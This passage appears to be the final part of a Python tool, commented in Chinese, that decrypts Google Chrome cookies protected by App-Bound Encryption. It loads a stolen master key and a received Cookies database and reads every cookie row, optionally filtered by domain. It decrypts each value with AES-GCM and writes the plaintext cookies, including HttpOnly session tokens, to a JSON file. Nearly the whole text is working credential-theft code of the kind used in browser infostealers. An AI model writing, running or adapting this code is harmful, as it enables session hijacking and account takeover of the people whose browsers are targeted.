    print(f"[+] 主密钥 → {key_path}")

    # 保存 Cookies SQLite 数据库
    cookies_db_path = ""
    if cookies_data:
        cookies_db_path = os.path.join(tempfile.gettempdir(), "Cookies_py.db")
        with open(cookies_db_path, "wb") as f:
            f.write(cookies_data)
        print(f"[+] Cookies DB ({len(cookies_data)} 字节) → {cookies_db_path}")

    if not cookies_data:
        sys.exit("[!] 未收到 Cookies DB 数据")

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 11：解密 Cookies
    # ══════════════════════════════════════════════════════════════════════════
    #
    # Chrome Cookies 存储在 SQLite 数据库中
    # 数据库路径：%LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies
    # 表结构（简化）：
    #   CREATE TABLE cookies (
    #     host_key TEXT,         -- 域名（如 ".google.com"）
    #     name TEXT,             -- Cookie 名称（如 "SAPISID"）
    #     path TEXT,             -- 路径（如 "/"）
    #     encrypted_value BLOB,  -- v20 加密值（我们需要解密的）
    #     expires_utc INTEGER,   -- 过期时间（Chrome 时间戳格式）
    #     is_secure INTEGER,     -- Secure 标志
    #     is_httponly INTEGER,   -- HttpOnly 标志
    #     samesite INTEGER       -- SameSite 策略
    #   );

    import sqlite3

    # 以只读模式打开（uri=True 允许使用 file:path?mode=ro 格式）
    con = sqlite3.connect(f"file:{cookies_db_path}?mode=ro", uri=True)

    # 查询指定域名下的所有 cookie（LIKE 模糊匹配；不指定 domain_filter 则导出全部）
    if domain_filter:
        rows = con.execute(
            "SELECT host_key, name, path, encrypted_value, "
            "       expires_utc, is_secure, is_httponly, samesite "
            "FROM cookies "
            "WHERE host_key LIKE ?",
            (f"%{domain_filter}%",)
        ).fetchall()
    else:
        rows = con.execute(
            "SELECT host_key, name, path, encrypted_value, "
            "       expires_utc, is_secure, is_httponly, samesite "
            "FROM cookies"
        ).fetchall()
    con.close()
    if domain_filter:
        print(f"[+] 匹配域名 '{domain_filter}' 的 Cookie 行数: {len(rows)}")
    else:
        print(f"[+] 导出全部 Cookie 行数: {len(rows)}")

    # ── Chrome 时间戳说明 ─────────────────────────────────────────────────────
    # Chrome 使用 Windows FILETIME 格式的微秒数，
    # 基准时间：1601-01-01 00:00:00 UTC
    # Unix 时间基准：1970-01-01 00:00:00 UTC
    # 差值：11644473600 秒（从1601到1970的秒数）
    # 转换公式：unix_time = (chrome_time - 11644473600 * 1000000) / 1000000
    CHROME_EPOCH_OFFSET_US = 11644473600 * 1000000  # 微秒差值

    # SameSite 枚举值映射
    SAMESITE_MAP = {-1: "None", 0: "None", 1: "Lax", 2: "Strict"}

    results = []
    for host, name, path, ev, exp, sec, http, ss in rows:
        blob = bytes(ev)   # encrypted_value 字段

        # ── 验证 v20/v10/v11 格式 ────────────────────────────────────────────
        # Chrome 127+: 使用 v20 前缀（App-Bound Encryption）
        # Chrome 80-126: 使用 v10/v11 前缀（DPAPI 加密）
        # 本工具处理的是 v20（ABE），但代码也兼容 v10/v11
        if len(blob) < 31 or blob[:3] not in (b'v20', b'v10', b'v11'):
            continue   # 格式不对，跳过

        # ── 解析 AES-GCM 密文结构 ────────────────────────────────────────────
        # 格式：[版本(3)][IV/nonce(12)][密文(N)][GCM标签(16)]
        # 最小合法长度：3 + 12 + 0 + 16 = 31 字节

        iv  = blob[3:15]    # 12 字节 AES-GCM nonce（每条 cookie 唯一随机值）
        tag = blob[-16:]    # 最后 16 字节 GCM 认证标签（完整性验证）
        ct  = blob[15:-16]  # 中间部分是实际的 AES-GCM 密文

        # ── AES-256-GCM 解密 ──────────────────────────────────────────────────
        # 参数说明：
        #   master_key: 32字节 AES-256 密钥（从 IElevator2 获得的明文）
        #   AES.MODE_GCM: 认证加密模式
        #   nonce=iv: 12字节随机 nonce（每条 cookie 不同）
        #
        # decrypt_and_verify 会：
        #   1. 解密密文 ct
        #   2. 验证 GCM 标签 tag（如果数据被篡改，会抛出 ValueError）
        try:
            pt  = AES.new(master_key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct, tag)
            val = pt.decode("utf-8", errors="replace")   # 解密后的 cookie 明文值

            # 转换时间戳（Chrome微秒 → Unix秒）
            if exp and exp > 0:
                exp_unix = int((exp - CHROME_EPOCH_OFFSET_US) / 1_000_000)
            else:
                exp_unix = -1   # 无过期时间（会话 cookie）

            results.append({
                "name":     name,
                "value":    val,
                "domain":   host,
                "path":     path,
                "expires":  exp_unix,
                "secure":   bool(sec),
                "httpOnly": bool(http),
                "sameSite": SAMESITE_MAP.get(ss, "Lax"),
            })
        except Exception:
            pass   # GCM 验证失败（数据损坏）或解密出错，跳过此条

    # ══════════════════════════════════════════════════════════════════════════
    # 步骤 12：输出结果
    # ══════════════════════════════════════════════════════════════════════════
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)
    print(f"\n[+] 成功解密 {len(results)} 条 Cookie → {out_path}")


# ══════════════════════════════════════════════════════════════════════════════
# 入口点
# ══════════════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    main()
